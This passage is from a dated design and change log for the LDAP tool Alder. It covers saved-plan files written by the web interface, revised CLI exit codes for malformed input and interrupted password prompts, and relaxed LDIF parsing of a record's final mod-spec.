- **No new API.** The command line's writer (`writeSaved`) runs over the
  API it already had: the plan's records without their baselines; a
  modification expecting the attributes it touches as `GET /entry` reads them
  now, by the name the entry returns; a deletion expecting the whole entry,
  exhaustively; a rename expecting the identity attribute, the naming values
  and the count below it; then the saved changes planned once more with
  `POST /plan`, and the file offered only when every change applies and the
  plan matches the one shown (action, membership, count below). It lives in
  `web/src/lib/save-plan.ts`, in its own component, next to the reader.
  Putting the writer behind a server endpoint would have moved a second copy
  of the format into `internal/api` for no gain; the command line's reader
  reads the page's file (checked in a throwaway test against
  `decodeSavedPlan` when this was written).
- **The same refusals.** Not saved: a plan with a conflict or an invalid
  change (a saved plan is applied whole or not at all), a password change
  (a saved plan never holds a password, and the page cannot supply it at
  apply: the command line can, with the password left out), a change that
  carries its own expectation, a withheld value, a sensitive attribute a
  modification would have to expect, a rename whose entry has no readable
  identity. The message says why, and nothing is downloaded.
- **What the file binds.** `host:port`, the bind DN and the configuration
  identity of the session, as the command line binds them; `input` is
  `changes`, with the SHA-256 of the staged changes as JSON, informational as
  it is for `alder plan`. `alderVersion` is the server's `/source` version.
- Hidden while the basket is exactly a loaded saved plan: that file is
  already the saved plan, and re-saving it would drop its expectations.

### 2026-12-28 — malformed input exits 7; Ctrl+C at a password prompt exits 5

From the CLI review of 2026-12-25 (p-12, m-6). Two outcomes moved out of 8,
"anything else", into the number that already described them. Exit codes are
covered by the 1.x promise (COMPATIBILITY.md, section 3), so this is recorded
as a change to it, not slipped in as a fix.

- **An input that does not parse exits 7.** `get 'bad dn'`, `search '(bad'`,
  an LDIF that does not parse, a file that is not the JSON document it
  should be (a snapshot, change requests, a package, a preflight artifact, a
  replication or configuration document) exited 8, beside "the server could
  not be reached". The fix for both is different: one is in what was typed,
  the other is to try again. 7 already said "the command line was wrong";
  what it names is part of it. The client's own checks use `malformedf`;
  Alder's refusals of the same kind -- `bad_request`, `ldif_mode_mismatch`,
  `snapshot_invalid`, `package_invalid`, `recovery_invalid` -- are mapped in
  `refusal`. Nothing was written in any of them.
- **Not moved:** a file that cannot be read (8: the path may be right and
  the disk wrong), a document that parses but fails its checksum or comes
  from a newer format (8: it is well formed, something else is wrong), a
  signature that does not verify (8, as SIGNING.md says), and a project that
  is not valid (3: `project validate` answers that question, and 3 is its
  documented answer, YAML syntax included).
- **Ctrl+C, SIGTERM or `--timeout` at a password prompt exits 5.** It exited
  8 (`interrupted`), while the same key at apply's question exits 5. At the
  prompt nothing has been sent with the password and nothing written, which
  is exactly what 5 says; the `Local` code stays `interrupted` (or
  `timeout`). Ctrl+C anywhere else still exits 8.
- **Why not leave it for 2.0.** The promise exists so a script's branches
  keep meaning what they meant. A script that branches on 8 to retry would
  retry a typo forever; on 7, it stops. The numbers move toward what the
  table already says, in the release that has not shipped yet (1.44), and
  COMPATIBILITY.md lists both under 1.44.

### 2026-12-28 — the last mod-spec of a record may leave out its "-"

N-10 of the CLI review: `replace: description` / `description: third` at the
end of a record, with no `-`, was refused as "not terminated", where
`ldapmodify` applies it. RFC 2849 asks for the `-`, but at the end of a
record nothing is ambiguous: the blank line ends the mod-spec, and a value
line naming another attribute is still refused. So the reader accepts it
there -- **when the mod-spec carries a value**. One with none (`replace:
description` and nothing after) removes every value, and is exactly what a
file cut short looks like; it still needs its `-`, and the error says how to
mean it. One reader serves the server, the client and the web interface,
so they all accept the same documents.
